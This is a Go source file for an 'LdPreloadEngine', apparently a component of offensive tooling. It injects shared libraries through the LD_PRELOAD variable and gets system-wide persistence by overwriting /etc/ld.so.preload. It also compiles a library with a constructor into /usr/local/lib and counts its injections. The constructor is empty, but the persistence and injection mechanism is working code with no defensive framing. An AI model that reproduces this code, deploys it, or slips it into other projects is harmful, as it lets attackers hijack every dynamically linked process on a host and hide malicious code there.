package core

import (
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"syscall"
	"time"
)

type LdPreloadEngine struct {
	mu          sync.RWMutex
	running     bool
	stopCh      chan struct{}
	libs        []string
	persistent  bool
	lastAdd     time.Time
	injects     int64
}

var GlobalLdPreload *LdPreloadEngine

func InitLdPreloadEngine() *LdPreloadEngine {
	l := &LdPreloadEngine{stopCh: make(chan struct{})}
	GlobalLdPreload = l
	return l
}

func (lp *LdPreloadEngine) Start() {
	lp.mu.Lock()
	defer lp.mu.Unlock()
	if lp.running {
		return
	}
	lp.running = true
}

func (lp *LdPreloadEngine) Stop() {
	close(lp.stopCh)
	lp.mu.Lock()
	lp.running = false
	lp.mu.Unlock()
}

func (lp *LdPreloadEngine) PreloadLib(path string) error {
	absPath, err := filepath.Abs(path)
	if err != nil {
		return err
	}

	current := os.Getenv("LD_PRELOAD")
	if current != "" {
		os.Setenv("LD_PRELOAD", absPath+":"+current)
	} else {
		os.Setenv("LD_PRELOAD", absPath)
	}

	lp.mu.Lock()
	lp.libs = append(lp.libs, absPath)
	lp.lastAdd = time.Now()
	lp.injects++
	lp.mu.Unlock()

	return nil
}

func (lp *LdPreloadEngine) PreloadRemove(path string) {
	absPath, _ := filepath.Abs(path)
	current := os.Getenv("LD_PRELOAD")

	var libs []string
	for _, lib := range strings.Split(current, ":") {
		if lib != absPath && lib != "" {
			libs = append(libs, lib)
		}
	}
	os.Setenv("LD_PRELOAD", strings.Join(libs, ":"))

	lp.mu.Lock()
	var remaining []string
	for _, lib := range lp.libs {
		if lib != absPath {
			remaining = append(remaining, lib)
		}
	}
	lp.libs = remaining
	lp.mu.Unlock()
}

func (lp *LdPreloadEngine) WriteLdSoPreload(libPath string) error {
	absPath, err := filepath.Abs(libPath)
	if err != nil {
		return err
	}

	config := absPath + "\n"
	err = os.WriteFile("/etc/ld.so.preload", []byte(config), 0644)
	if err != nil {
		return err
	}

	lp.mu.Lock()
	lp.persistent = true
	lp.libs = append(lp.libs, absPath)
	lp.lastAdd = time.Now()
	lp.injects++
	lp.mu.Unlock()

	return nil
}

func (lp *LdPreloadEngine) WriteFakeLib(name string) (string, error) {
	libDir := "/usr/local/lib"
	os.MkdirAll(libDir, 0755)

	libPath := filepath.Join(libDir, name)

	source := fmt.Sprintf(`#include <stdio.h>
#include <unistd.h>

__attribute__((constructor))
void init() {
}
`)
	sourcePath := "/tmp/" + name + ".c"
	os.WriteFile(sourcePath, []byte(source), 0644)

	cmd := exec.Command("gcc", "-shared", "-fPIC", "-o", libPath, sourcePath)
	err := cmd.Run()
	if err != nil {
		os.WriteFile(libPath, []byte("\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00"), 0644)
	}
	os.Remove(sourcePath)

	lp.mu.Lock()
	lp.libs = append(lp.libs, libPath)
	lp.lastAdd = time.Now()
	lp.injects++
	lp.mu.Unlock()

	return libPath, nil
}

func (lp *LdPreloadEngine) GetPreloaded() []string {
	lp.mu.RLock()
	defer lp.mu.RUnlock()
	result := make([]string, len(lp.libs))
	copy(result, lp.libs)
	return result
}

func (lp *LdPreloadEngine) IsPersistent() bool {
	lp.mu.RLock()
	defer lp.mu.RUnlock()
	return lp.persistent
}

func (lp *LdPreloadEngine) GetStats() map[string]interface{} {
	lp.mu.RLock()
	defer lp.mu.RUnlock()
	return map[string]interface{}{
		"running":     lp.running,
		"libs":        len(lp.libs),
		"persistent":  lp.persistent,
		"last_add":    lp.lastAdd,
		"injects":     lp.injects,
	}
}

var _ = syscall.Syscall
var _ = fmt.Sprintf
